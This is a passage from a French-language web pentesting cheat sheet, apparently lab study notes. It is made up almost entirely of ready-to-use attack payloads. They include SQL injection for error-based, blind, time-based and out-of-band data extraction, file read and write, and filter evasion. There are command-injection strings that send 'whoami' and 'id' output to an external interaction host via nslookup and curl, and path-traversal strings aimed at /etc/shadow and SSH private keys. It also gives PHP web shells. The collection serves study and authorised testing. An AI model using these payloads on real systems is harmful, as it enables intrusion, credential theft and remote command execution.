' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT column_name FROM information_schema.columns WHERE table_name=0x<NOM_EN_HEXADECIMAL> LIMIT <N>,1)))-- -
-- SQL-E36 error-based mysql verbose group_concat tranche
' AND EXTRACTVALUE(1,CONCAT(0x7e,SUBSTRING((SELECT GROUP_CONCAT(<COLONNE>) FROM <TABLE>),<POS>,31)))-- -
```

Le message de SQL-E10 a la forme `Duplicate entry '<valeur>~1' for key 'group_key'`.

**Oracle**

```sql
-- SQL-E7 error-based oracle verbose xmltype
' AND 1=(SELECT UPPER(XMLTYPE(CHR(60)||CHR(58)||(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>' AND ROWNUM=1)||CHR(62))) FROM dual)-- -
-- SQL-E24 error-based oracle verbose xmltype concatenation
'||(SELECT XMLTYPE(CHR(60)||CHR(58)||(SELECT user FROM dual)||CHR(62)) FROM dual)||'
-- SQL-E14 error-based oracle verbose utl_inaddr
' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT user FROM dual))-- -
-- SQL-E15 error-based oracle verbose ctxsys
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))-- -
-- SQL-E37 error-based oracle verbose row N rownum
(SELECT <COLONNE> FROM (SELECT <COLONNE>, ROWNUM r FROM <TABLE>) WHERE r=<N>)
-- SQL-E37 error-based oracle verbose row N fetch 12c
(SELECT <COLONNE> FROM <TABLE> OFFSET <N> ROWS FETCH NEXT 1 ROWS ONLY)
-- SQL-E38 error-based oracle verbose listagg
(SELECT LISTAGG(<COLONNE>,',') WITHIN GROUP (ORDER BY <COLONNE>) FROM <TABLE>)
-- SQL-E39 error-based oracle verbose version
(SELECT banner FROM v$version WHERE ROWNUM=1)
-- SQL-E39 error-based oracle verbose schema tables
(SELECT table_name FROM all_tables WHERE ROWNUM=1)
-- SQL-E39 error-based oracle verbose schema colonnes
(SELECT column_name FROM all_tab_columns WHERE table_name='<TABLE_EN_MAJUSCULES>' AND ROWNUM=1)
```

Les lignes SQL-E37 à SQL-E39 sont des sous-requêtes : elles se placent à la place de la sous-requête interne de SQL-E7 ou de SQL-E24. Dans SQL-E7, `<N>` commence à 1 pour ROWNUM et à 0 pour FETCH.

**Microsoft SQL Server**

```sql
-- SQL-E6 error-based microsoft verbose convert
' AND 1=CONVERT(int,(SELECT TOP 1 <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>'))-- -
-- SQL-E21 error-based microsoft verbose cast
' AND 1=CAST((SELECT TOP 1 name FROM sys.databases) AS int)-- -
-- SQL-E12 error-based microsoft verbose version
' AND 1=CONVERT(int,@@version)-- -
-- SQL-E12 error-based microsoft verbose utilisateur
' AND 1=CONVERT(int,SYSTEM_USER)-- -
-- SQL-E12 error-based microsoft verbose utilisateur de la base
' AND 1=CONVERT(int,USER_NAME())-- -
-- SQL-E12 error-based microsoft verbose base courante
' AND 1=CONVERT(int,DB_NAME())-- -
-- SQL-E12 error-based microsoft verbose nom du serveur
' AND 1=CONVERT(int,@@servername)-- -
-- SQL-E13 error-based microsoft verbose string_agg
' AND 1=CONVERT(int,(SELECT STRING_AGG(name,',') FROM sys.tables))-- -
-- SQL-E13 error-based microsoft verbose for xml path
' AND 1=CONVERT(int,CONVERT(varchar(max),(SELECT name+',' FROM sys.tables FOR XML PATH(''))))-- -
-- SQL-E43 error-based microsoft verbose tables row N not in
' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sys.tables WHERE name NOT IN (SELECT TOP <N> name FROM sys.tables)))-- -
-- SQL-E43 error-based microsoft verbose tables row N fetch 2012
' AND 1=CONVERT(int,(SELECT name FROM sys.tables ORDER BY 1 OFFSET <N> ROWS FETCH NEXT 1 ROWS ONLY))-- -
-- SQL-E44 error-based microsoft verbose schema colonnes
' AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='<TABLE>' AND column_name NOT IN ('<COL1>','<COL2>')))-- -
-- SQL-E45 error-based microsoft verbose prefix guard
' AND 1=CONVERT(int,'~'+(SELECT TOP 1 <COLONNE> FROM <TABLE>))-- -
-- SQL-E22 error-based microsoft verbose regroupement
' HAVING 1=1-- -
-- SQL-E22 error-based microsoft verbose regroupement
' GROUP BY <COLONNE> HAVING 1=1-- -
```

SQLite n'a pas de payload de verbose error sur les données : voir les conditional errors.

#### Conditional errors

**PostgreSQL**

```sql
-- SQL-E3 error-based postgresql conditional
' AND 1=(SELECT CASE WHEN (<COND>) THEN 1/(SELECT 0) ELSE 1 END)-- -
-- SQL-E19 error-based postgresql conditional conversion
' AND 1=(SELECT CASE WHEN (<COND>) THEN CAST((SELECT 'a') AS int) ELSE 1 END)-- -
-- SQL-E31 error-based postgresql conditional multi-row
' AND 1=(SELECT CASE WHEN (<COND>) THEN (SELECT 1 UNION SELECT 2) ELSE 1 END)-- -
-- SQL-E32 error-based postgresql conditional concatenation
'||(SELECT CASE WHEN (<COND>) THEN CAST(1/(SELECT 0) AS text) ELSE '' END)||'
```

**MySQL et MariaDB**

```sql
-- SQL-E11 error-based mysql conditional
' AND IF(<COND>,(SELECT table_name FROM information_schema.tables),'a')-- -
-- SQL-E20 error-based mysql conditional case union
' AND (SELECT CASE WHEN (<COND>) THEN (SELECT 1 UNION SELECT 2) ELSE 1 END)=1-- -
```

**Oracle**

```sql
-- SQL-E1 error-based oracle conditional
'||(SELECT CASE WHEN (<COND>) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
-- SQL-E40 error-based oracle conditional and
' AND 1=(SELECT CASE WHEN (<COND>) THEN 1/0 ELSE 1 END FROM dual)-- -
-- SQL-E41 error-based oracle conditional to_number
'||(SELECT CASE WHEN (<COND>) THEN TO_CHAR(TO_NUMBER('a')) ELSE '' END FROM dual)||'
-- SQL-E42 error-based oracle conditional multi-row
'||(SELECT CASE WHEN (<COND>) THEN TO_CHAR((SELECT 1 FROM dual UNION ALL SELECT 2 FROM dual)) ELSE '' END FROM dual)||'
```

**Microsoft SQL Server**

```sql
-- SQL-E2 error-based microsoft conditional
' AND 1=(SELECT CASE WHEN (<COND>) THEN 1/0 ELSE 1 END)-- -
-- SQL-E23 error-based microsoft conditional stacked queries
'; IF (<COND>) SELECT 1/0-- -
-- SQL-E46 error-based microsoft conditional convert
' AND 1=(SELECT CASE WHEN (<COND>) THEN CONVERT(int,'a') ELSE 1 END)-- -
-- SQL-E47 error-based microsoft conditional concatenation
'+(SELECT CASE WHEN (<COND>) THEN CAST(1/0 AS varchar) ELSE '' END)+'
```

**SQLite**

```sql
-- SQL-E16 error-based sqlite conditional
' AND (SELECT CASE WHEN (<COND>) THEN abs(-9223372036854775808) ELSE 1 END)=1-- -
-- SQL-E25 error-based sqlite conditional json
' AND (SELECT CASE WHEN (<COND>) THEN json('{') ELSE 1 END)=1-- -
```

La forme par concaténation avec `||` s'applique aussi à SQLite. En contexte numérique, retirer l'apostrophe initiale des formes `AND`.

### SQL injection - Time-based

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-T1 | Time-based simple, aucune sortie visible | Réponse plus lente d'environ `<DELAI>` secondes | Mesurer d'abord le temps normal ; refaire avec une durée différente pour vérifier que le temps suit |
| SQL-T2 | Time-based conditionnel | Délai seulement si la condition est vraie | Réglage Intruder : une seule requête simultanée |
| SQL-T3 | Time-based conditionnel avec extraction | Délai si le caractère testé est le bon | PostgreSQL : le point-virgule s'envoie en `%3b` dans un cookie |
| SQL-T4 | Repli quand la pause est filtrée | Durée variable | Imprécis et lourd pour le serveur ; MySQL seulement |

**Oracle**

```sql
-- SQL-T1 time-based oracle simple
'||dbms_pipe.receive_message(('a'),<DELAI>)-- -
-- SQL-T2 time-based oracle conditional
' || (SELECT CASE WHEN (<COND>) THEN 'a'||dbms_pipe.receive_message(('a'),<DELAI>) ELSE NULL END FROM dual)-- -
```

**Microsoft SQL Server**

```sql
-- SQL-T1 time-based microsoft simple
'; WAITFOR DELAY '0:0:<DELAI>'-- -
-- SQL-T2 time-based microsoft conditional
'; IF (<COND>) WAITFOR DELAY '0:0:<DELAI>'-- -
-- SQL-T3 time-based microsoft extraction
'; IF (SELECT COUNT(*) FROM <TABLE> WHERE username='<UTILISATEUR>' AND SUBSTRING(<COLONNE>,1,1)='a')=1 WAITFOR DELAY '0:0:<DELAI>'-- -
```

**PostgreSQL**

```sql
-- SQL-T1 time-based postgresql simple
'||pg_sleep(<DELAI>)-- -
-- SQL-T2 time-based postgresql conditional
'%3BSELECT CASE WHEN (<COND>) THEN pg_sleep(<DELAI>) ELSE pg_sleep(0) END-- -
-- SQL-T3 time-based postgresql extraction
'%3BSELECT CASE WHEN (ASCII(SUBSTRING((SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>'),1,1))>109) THEN pg_sleep(<DELAI>) ELSE pg_sleep(0) END-- -
```

**MySQL et MariaDB**

```sql
-- SQL-T1 time-based mysql simple
' AND SLEEP(<DELAI>)-- -
-- SQL-T2 time-based mysql conditional
' AND IF(<COND>,SLEEP(<DELAI>),0)-- -
-- SQL-T4 time-based mysql benchmark
' AND IF(<COND>,BENCHMARK(5000000,SHA1('a')),0)-- -
```

### SQL injection - Out-of-band

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-O1 | Interaction DNS, Microsoft | Requête DNS reçue par le serveur d'interaction | Droits nécessaires ; stacked query ; pare-feu sortant possible |
| SQL-O2 | Interaction DNS, PostgreSQL | Requête DNS reçue | Droits élevés (superutilisateur) ; stacked query |
| SQL-O3 | Interaction DNS, Oracle | Requête DNS reçue | Droits élevés ; à placer dans une expression de la requête |
| SQL-O4 | Exfiltration | Valeur dans le sous-domaine reçu | Placer la sous-requête dans le sous-domaine ; étiquette DNS limitée à 63 caractères et à des caractères valides |
| SQL-O5 | Interaction DNS, Oracle via XML | Requêtes DNS et HTTP reçues | Corrigé sur les versions récentes d'Oracle |
| SQL-O6 | Interaction, MySQL | Requête DNS ou SMB reçue | Serveur Windows ; privilège FILE et variable secure_file_priv ; inopérant sous Linux |

Pour relever les interactions, voir [[#Outils Burp - Collaborator]]. Dans un cookie ou une URL, encoder les caractères spéciaux (`%`, `?`, `:`, `;`, `=`, espace).

**Oracle**

```sql
-- SQL-O3 out-of-band oracle utl_inaddr
UTL_INADDR.get_host_address('<COLLAB>')
-- SQL-O5 out-of-band oracle xml interaction
x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://<COLLAB>/"> %remote;]>'),'/l') FROM dual-- -
-- SQL-O4 out-of-band oracle exfiltration
x'||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>')||'.<COLLAB>/"> %remote;]>'),'/l') FROM dual)||'
```

**Microsoft SQL Server**

```sql
-- SQL-O1 out-of-band microsoft xp_dirtree
'; exec master..xp_dirtree '//<COLLAB>/a'-- -
-- SQL-O4 out-of-band microsoft exfiltration
'; DECLARE @p VARCHAR(99); SET @p=(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>'); EXEC('master..xp_dirtree "//'+@p+'.<COLLAB>/a"')-- -
```

**PostgreSQL**

```sql
-- SQL-O2 out-of-band postgresql copy
'; copy (SELECT '') to program 'nslookup <COLLAB>'-- -
```

**MySQL et MariaDB**

```sql
-- SQL-O6 out-of-band mysql load_file
' AND LOAD_FILE(CONCAT('\\\\',(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>'),'.<COLLAB>\\a'))-- -
```

### SQL injection - Fichiers et bypass de filtre

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-F1 | Lecture de fichier, MySQL | Contenu du fichier dans la page | Privilège FILE et variable secure_file_priv |
| SQL-F2 | Lecture de fichier, PostgreSQL | Contenu du fichier dans la page | Superutilisateur ou rôle dédié |
| SQL-F3 | Lecture de fichier, Microsoft | Contenu du fichier dans la page | Droits d'administration |
| SQL-F4 | Écriture de fichier, MySQL | Fichier créé à l'emplacement visé | Mêmes prérequis que SQL-F1 ; choisir un nom neutre |
| SQL-F5 | Écriture de fichier, PostgreSQL | Fichier créé à l'emplacement visé | Mêmes prérequis que SQL-F2 |
| SQL-X1 | Filtre sur la casse ou sur le mot UNION | Requête acceptée | Casse mélangée |
| SQL-X2 | Filtre sur les mots-clés ou les espaces | Requête acceptée | Commentaire en ligne, tabulation ou saut de ligne à la place de l'espace |
| SQL-X3 | Filtre sur les guillemets | Requête acceptée | Valeur hexadécimale à la place de la chaîne |

**Lecture et écriture de fichiers**

```sql
-- SQL-F1 fichier lecture mysql
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL-- -
-- SQL-F2 fichier lecture postgresql
' UNION SELECT pg_read_file('/etc/passwd'),NULL-- -
-- SQL-F3 fichier lecture microsoft
' UNION SELECT BulkColumn,NULL FROM OPENROWSET(BULK '<CHEMIN>', SINGLE_CLOB) AS x-- -
-- SQL-F4 fichier ecriture mysql
' UNION SELECT '<VALEUR>',NULL INTO OUTFILE '<CHEMIN>'-- -
-- SQL-F5 fichier ecriture postgresql
'; COPY (SELECT '<VALEUR>') TO '<CHEMIN>'-- -
```

À utiliser uniquement dans un environnement autorisé et isolé : ces fonctions sortent du cadre des labs habituels.

**Bypass de filtre**

```sql
-- SQL-X1 filtre casse
' UnIoN SeLeCt NULL,NULL-- -
-- SQL-X2 filtre commentaire en ligne
' UN/**/ION SEL/**/ECT NULL,NULL-- -
-- SQL-X2 filtre espace remplace
'/**/UNION/**/SELECT/**/NULL,NULL-- -
-- SQL-X2 filtre espace saut de ligne
'%0aUNION%0aSELECT%0aNULL,NULL-- -
-- SQL-X2 filtre espace tabulation
'%09UNION%09SELECT%09NULL,NULL-- -
-- SQL-X3 filtre guillemets hexadecimal
' UNION SELECT NULL,NULL FROM <TABLE> WHERE username=0x61646d696e-- -
```

Dans un corps XML, encoder les caractères du payload en entités XML pour passer un filtre ; un double encodage d'URL est aussi à essayer.

Équivalent de LIMIT 1 pour obtenir une seule ligne : `ROWNUM=1` sur Oracle, `TOP 1` sur Microsoft, `LIMIT 1` sur MySQL, PostgreSQL et SQLite.

## Command injection

Note détaillée : [[Command-injection]] ; fiches : [[Command-injection]]

**Quand l'utiliser** : une valeur envoyée à l'application finit dans une commande exécutée par un interpréteur de commandes (valeur de paramètre, header, nom de fichier).
**Détection** : envoyer un séparateur suivi d'une commande inoffensive ; observer la sortie, un délai ou une interaction réseau. Le séparateur ne fonctionne que si la commande passe par un interpréteur.

Encodage utile dans une URL : `&` en `%26`, `;` en `%3b`, `|` en `%7c`, saut de ligne en `%0a`, espace en `+` ou `%20`.

### Command injection - Détection et sortie visible

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CMD-1 | Valeur hors guillemets, sortie renvoyée | Le nom du compte apparaît dans la réponse | La sortie doit être affichée |
| CMD-2 | Test neutre | Le marqueur apparaît dans la réponse | Le second esperluette isole la suite de la commande d'origine ; un filtre peut retirer la sortie |
| CMD-3 | Consommer la valeur d'origine | Résultat de la commande injectée | Le tube passe la sortie de la première commande à la seconde |
| CMD-4 | Unix, séparateur point-virgule | Identifiant du compte dans la réponse | Le point-virgule est parfois filtré |
| CMD-5 | Unix, substitution de commande | Identifiant du compte dans la réponse | Valable entre guillemets doubles, pas entre guillemets simples |
| CMD-6 | Valeur entre guillemets | Identifiant du compte dans la réponse | Fermer le guillemet puis le rouvrir ; une erreur de syntaxe du shell révèle le contexte |
| CMD-7 | Windows, cmd | Version du système | `ver` est interne à cmd |
| CMD-8 | Windows, variable d'environnement | Nom du compte courant | Peut différer du résultat de whoami pour un service |

**Commun à Unix et Windows**

```text
# CMD-1 command injection simple sortie visible
1|whoami
# CMD-2 detection marqueur
& echo <MARQUEUR> &
# CMD-3 tube
|whoami
```

**Unix**

```bash
# CMD-4 point virgule
; id
# CMD-5 substitution
$(id)
# CMD-5 substitution
`id`
# CMD-6 guillemet simple
'; id; '
# CMD-6 guillemet double
"; id; "
```

**Windows (cmd)**

```text
# CMD-7 version
& ver &
# CMD-8 variable
& echo %USERNAME% &
```

### Command injection - Séparateurs

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CMD-9 | Séparateurs à essayer en premier | La commande injectée s'exécute | La sémantique dépend du code de retour de la commande d'origine pour la double esperluette et le double tube |
| CMD-10 | Point-virgule et saut de ligne | La commande injectée s'exécute | Valables sous Unix ; le point-virgule l'est aussi sous PowerShell, pas sous cmd |
| CMD-11 | Retour chariot | La commande injectée s'exécute | Selon l'interpréteur |

**Unix et Windows (cmd)**

```text
# CMD-9 separateur esperluette
&
# CMD-9 separateur double esperluette
&&
# CMD-9 separateur tube
|
# CMD-9 separateur double tube
||
```

**Unix**

```text
# CMD-10 separateur point virgule
;
# CMD-10 separateur saut de ligne
%0a
# CMD-11 separateur retour chariot
%0d%0a
```

**Windows (PowerShell)**

```text
# CMD-10 separateur point virgule
;
```

### Command injection - Time-based

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CMD-12 | Unix, le plus direct | Réponse plus lente d'environ dix secondes | Comparer avec un temps de référence mesuré plusieurs fois |
| CMD-13 | Unix, sleep filtré | Environ dix secondes | L'option est propre à Unix ; 127.0.0.1 évite toute sortie réseau |
| CMD-14 | Windows, ping | Environ neuf à dix secondes | La première requête est immédiate |
| CMD-15 | Windows, timeout | Environ dix secondes | Refuse parfois une entrée redirigée |
| CMD-16 | PowerShell | Environ dix secondes | Seulement si PowerShell est l'interpréteur |

Pour contrôler, refaire avec cinq puis dix secondes : le temps doit suivre la valeur. Une réponse qui dépasse le délai de Burp doit être attendue.

**Unix**

```bash
# CMD-12 time-based sleep
& sleep 10 &
# CMD-13 time-based ping unix
& ping -c 10 127.0.0.1 &
```

**Windows (cmd)**

```text
# CMD-14 time-based ping windows
& ping -n 10 127.0.0.1 &
# CMD-15 time-based timeout
& timeout /t 10 &
```

**Windows (PowerShell)**

```text
# CMD-16 time-based start-sleep
; Start-Sleep 10;
```

### Command injection - Redirection de sortie

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CMD-17 | Unix, répertoire web inscriptible connu | Contenu de la sortie dans la réponse du GET | Trouver un répertoire servi (images ou fichiers statiques vus dans le trafic) ; le fichier reste en place, choisir un nom neutre |
| CMD-18 | Capturer aussi les erreurs | Texte d'erreur éventuellement lisible | Même contrainte que CMD-17 |
| CMD-19 | Windows, racine web | Lecture du fichier par GET | Chemins différents, par exemple sous inetpub |

Après la redirection, lire le fichier avec `GET <CHEMIN>/<FICHIER>.txt`.

**Unix**

```bash
# CMD-17 redirection unix
& whoami > /var/www/static/<FICHIER>.txt &
# CMD-18 redirection avec erreurs
& id > <CHEMIN>/<FICHIER>.txt 2>&1 &
```

**Windows (cmd)**

```text
# CMD-19 redirection windows
& whoami > C:\<CHEMIN>\<FICHIER>.txt &
```

### Command injection - Out-of-band

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CMD-20 | Prouver l'exécution sans sortie | Requête DNS reçue côté serveur d'interaction | Sortie DNS nécessaire ; nslookup peut manquer sur des images Unix minimales |
| CMD-21 | Exfiltrer une courte valeur, Unix | Valeur dans le sous-domaine reçu | 63 caractères au plus par étiquette, sans espace ni symbole |
| CMD-22 | Exfiltrer une variable, Windows | Nom dans la requête reçue | Pas de guillemets inversés sous cmd ; pour une commande, utiliser une boucle for /f |
| CMD-23 | Interaction HTTP | Requête HTTP reçue | HTTP sortant souvent bloqué, DNS souvent autorisé |
| CMD-24 | Valeur plus longue par HTTP | Valeur codée dans le chemin | Petites quantités seulement |

Pour relever les interactions, voir [[#Outils Burp - Collaborator]].

**Unix et Windows (cmd)**

```text
# CMD-20 out-of-band interaction dns
& nslookup <COLLAB> &
```

**Unix**

```bash
# CMD-21 out-of-band exfiltration guillemets inverses
& nslookup `whoami`.<COLLAB> &
# CMD-21 out-of-band exfiltration substitution
& nslookup $(whoami).<COLLAB> &
# CMD-23 out-of-band http curl
& curl http://<COLLAB>/ &
# CMD-23 out-of-band http wget
& wget http://<COLLAB>/ &
# CMD-24 out-of-band http exfiltration
& curl http://<COLLAB>/`id|base64 -w0` &
```

**Windows (cmd)**

```text
# CMD-22 out-of-band exfiltration variable
& nslookup %USERNAME%.<COLLAB> &
```

### Command injection - Bypass de filtre

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CMD-25 | Unix, espace filtré | La commande s'exécute | Les accolades dépendent de Bash, IFS dépend du shell |
| CMD-26 | Unix, mot filtré | La commande s'exécute | Efficace si le filtre est naïf |
| CMD-27 | Unix, barre oblique filtrée | Le chemin est reconstruit | Bash |
| CMD-28 | Windows cmd, mot filtré | La commande s'exécute | cmd seulement |
| CMD-29 | Windows, espace filtré | L'espace est reconstruit | Dépend de la variable ; fragile |
| CMD-30 | Filtre appliqué avant le décodage | Le séparateur passe | Selon la chaîne de traitement |

**Unix**

```bash
# CMD-25 espace filtre ifs
cat${IFS}/etc/passwd
# CMD-25 espace filtre ifs
cat$IFS$9/etc/passwd
# CMD-25 espace filtre accolades
{cat,/etc/passwd}
# CMD-25 espace filtre tabulation
cat%09/etc/passwd
# CMD-26 mot filtre guillemet simple
w'h'oami
# CMD-26 mot filtre guillemet double
w"h"oami
# CMD-26 mot filtre antislash
who\ami
# CMD-27 barre oblique filtree
${PATH:0:1}
```

**Windows (cmd)**

```text
# CMD-28 mot filtre accent circonflexe
who^ami
# CMD-29 espace filtre variable
%PROGRAMFILES:~10,1%
```

**Commun à Unix et Windows**

```text
# CMD-30 encodage url
%26
# CMD-30 double encodage
%252f
```

## Path traversal

Note détaillée : [[Path-traversal]] ; fiches : [[Path-traversal-cas-simple]], [[Path-traversal-chemin-absolu]], [[Path-traversal-sequences-et-encodage]], [[Path-traversal-prefixe-et-extension]]

**Quand l'utiliser** : une valeur envoyée par l'utilisateur sert de nom ou de chemin de fichier, par exemple un paramètre de type nom de fichier.
**Détection** : relever la valeur normale, une valeur inexistante, puis une valeur de path traversal, et comparer le code, la taille et le contenu de la réponse. Des séquences en trop restent sans effet à la racine.

Dans les payloads, le paramètre s'écrit `<PARAM>=<valeur>` ; seule la valeur est donnée. Avec curl, utiliser `--path-as-is` ; dans le navigateur, la barre d'adresse normalise les séquences. Dans Burp, contrôler la requête brute réellement envoyée : la saisie peut ré-encoder `%25`.

### Path traversal - Séquences simples

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-1 | Linux, aucune validation | Lignes de la forme `root:x:0:0:` dans le corps | Le Content-Type peut rester celui d'une image ; lire le corps |
| PTH-2 | Séquence en trop | Même résultat que PTH-1 | Les séquences en excès sont sans effet |
| PTH-3 | Windows | Contenu de win.ini | L'antislash peut aussi être encodé |

**Unix**

```text
# PTH-1 path traversal simple unix
../../../etc/passwd
# PTH-2 path traversal simple unix sequence en trop
../../../../etc/passwd
```

**Windows**

```text
# PTH-3 path traversal simple windows
..\..\..\windows\win.ini
# PTH-3 path traversal windows antislash encode
..%5c..%5c..%5cwindows%5cwin.ini
# PTH-3 path traversal windows antislash double encodage
..%255c..%255c..%255cwindows%255cwin.ini
```

### Path traversal - Séquences imbriquées

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-4 | Un seul passage de suppression de la séquence | Contenu du fichier, alors que la forme simple échoue | Inefficace si la suppression est récursive |
| PTH-5 | Même cas, avec antislash | Contenu du fichier | Sur Windows |

**Unix**

```text
# PTH-4 sequences imbriquees
....//
# PTH-4 sequences imbriquees complet
....//....//....//etc/passwd
# PTH-4 sequences imbriquees variante
..././..././..././etc/passwd
```

**Windows**

```text
# PTH-5 sequences imbriquees antislash
....\/
# PTH-5 sequences imbriquees antislash complet
....\/....\/....\/etc/passwd
# PTH-5 sequences imbriquees windows
....\\....\\....\\windows\\win.ini
```

### Path traversal - Encodages

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-6 | Filtre avant un décodage | Forme brute refusée, forme encodée acceptée | Encodage simple |
| PTH-7 | Filtre suivi de deux décodages | Contenu du fichier | Encoder le seul `/` est souvent plus fiable |
| PTH-8 | Décodeur ancien ou normalisation Unicode | Contenu du fichier | Rare sur les piles récentes |

Une erreur différente entre la forme brute et la forme encodée indique déjà où se trouve le filtre.

**Encodage simple**

```text
# PTH-6 encodage simple
%2e%2e%2f
# PTH-6 encodage simple complet
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
# PTH-6 encodage simple barre oblique
..%2f..%2f..%2fetc/passwd
```

**Double encodage**

```text
# PTH-7 double encodage
%252e%252e%252f
# PTH-7 double encodage complet
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd
# PTH-7 double encodage barre oblique
..%252f..%252f..%252fetc/passwd
```

**Encodage non standard**

```text
# PTH-8 encodage non standard
..%c0%af
# PTH-8 encodage non standard complet
..%c0%af..%c0%af..%c0%afetc/passwd
# PTH-8 encodage unicode
..%ef%bc%8f
# PTH-8 encodage unicode complet
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd
```

### Path traversal - Chemin absolu

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-9 | La séquence est bloquée mais la valeur sert de chemin telle quelle | Contenu du fichier alors que la forme avec séquences est refusée | Échoue si l'application ajoute toujours un préfixe |

```text
# PTH-9 chemin absolu unix
/etc/passwd
# PTH-9 chemin absolu windows
C:\windows\win.ini
# PTH-9 chemin absolu windows
/windows/win.ini
```

### Path traversal - Préfixe

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-10 | L'application vérifie que la valeur commence par le répertoire de base | Contenu du fichier | Reprendre exactement la base vue dans une requête normale ; échoue si l'application canonise avant de comparer |
| PTH-11 | Préfixe imposé et suppression non récursive | Contenu du fichier | Combinaison de PTH-10 et PTH-4 |

```text
# PTH-10 prefixe impose
/var/www/images/../../../etc/passwd
# PTH-11 prefixe et sequences imbriquees
/var/www/images/....//....//....//etc/passwd
```

### Path traversal - Extension et octet nul

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-12 | L'application exige une extension donnée | Fichier lu malgré l'extension | Utiliser une extension déjà vue dans les requêtes normales ; ne fonctionne plus sur les piles récentes, à essayer en dernier |

```text
# PTH-12 extension octet nul png
../../../etc/passwd%00.png
# PTH-12 extension octet nul jpg
../../../etc/passwd%00.jpg
```

### Path traversal - Fichiers cibles

La lecture dépend des droits du processus. Le path traversal lit un fichier, pas un répertoire.

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| PTH-13 | Preuve de lecture, Linux | Contenu du fichier | Fichiers présents sur presque tout système |
| PTH-14 | Contexte du processus, Linux | Variables ou ligne de commande | Utile pour trouver des chemins et des secrets |
| PTH-15 | Configuration et application, Linux | Fichiers de configuration | Chemin de l'application à déduire |
| PTH-16 | Identifiants, Linux | Clé ou condensat | `/etc/shadow` est en général illisible sans privilèges élevés |
| PTH-17 | Windows | Contenu du fichier | Chemins de IIS pour les fichiers de configuration |

**Linux**

```text
# PTH-13 fichier cible preuve
/etc/passwd
# PTH-13 fichier cible preuve
/etc/hosts
# PTH-13 fichier cible preuve
/etc/hostname
# PTH-13 fichier cible preuve
/etc/os-release
# PTH-13 fichier cible preuve
/proc/version
# PTH-14 fichier cible processus
/proc/self/environ
# PTH-14 fichier cible processus
/proc/self/cmdline
# PTH-15 fichier cible configuration
/etc/nginx/nginx.conf
# PTH-15 fichier cible configuration
/etc/apache2/apache2.conf
# PTH-16 fichier cible identifiants
/home/<UTILISATEUR>/.ssh/id_rsa
# PTH-16 fichier cible identifiants
/root/.ssh/id_rsa
# PTH-16 fichier cible identifiants
/etc/shadow
```

**Windows**

```text
# PTH-17 fichier cible windows
C:\windows\win.ini
# PTH-17 fichier cible windows
C:\windows\system32\drivers\etc\hosts
# PTH-17 fichier cible iis
C:\inetpub\wwwroot\web.config
# PTH-17 fichier cible iis
C:\windows\system32\inetsrv\config\applicationHost.config
# PTH-17 fichier cible ancien
C:\boot.ini
```

La liste Burp dédiée au path traversal est décrite dans [[#Outils Burp - Intruder]].

## File upload

Note détaillée : [[File-upload]] ; fiches : [[File-upload-web-shell]], [[File-upload-validation-content-type]], [[File-upload-liste-noire]]

**Quand l'utiliser** : l'application accepte un fichier de l'utilisateur et le range dans un répertoire où le serveur exécute les scripts.
**Détection** : uploader un fichier inoffensif, retrouver son adresse de service dans l'historique du proxy (filtre Images), puis voir si le dossier exécute les scripts.

### File upload - Web shells

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| FUP-1 | Lecture d'un fichier précis | Contenu du fichier dans la réponse | Web shell PHP minimal |
| FUP-2 | Exécution de commandes | Sortie de la commande dans la réponse | Web shell PHP polyvalent |
| FUP-3 | Appel du fichier uploadé | La réponse contient la sortie du script, pas son code | Depuis Repeater, remplacer le nom du fichier de l'URL de service par celui du script ; un texte brut signifie que le dossier n'exécute pas |

**PHP**

```text
# FUP-1 web shell lecture fichier
<?php echo file_get_contents('/home/<UTILISATEUR>/secret'); ?>
# FUP-2 web shell commande
<?php system($_GET['command']); ?>
# FUP-3 appel du web shell
GET <CHEMIN>/<FICHIER>.php?command=id
```

### File upload - Type MIME

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| FUP-4 | Refus mentionnant des types MIME autorisés | Réponse de succès, puis exécution à l'appel | Modifier le Content-Type de la partie fichier du corps multipart, jamais celui de la requête principale (il porte la limite du multipart) |

```text
# FUP-4 type mime partie fichier
Content-Type: image/jpeg
```

### File upload - Techniques de bypass

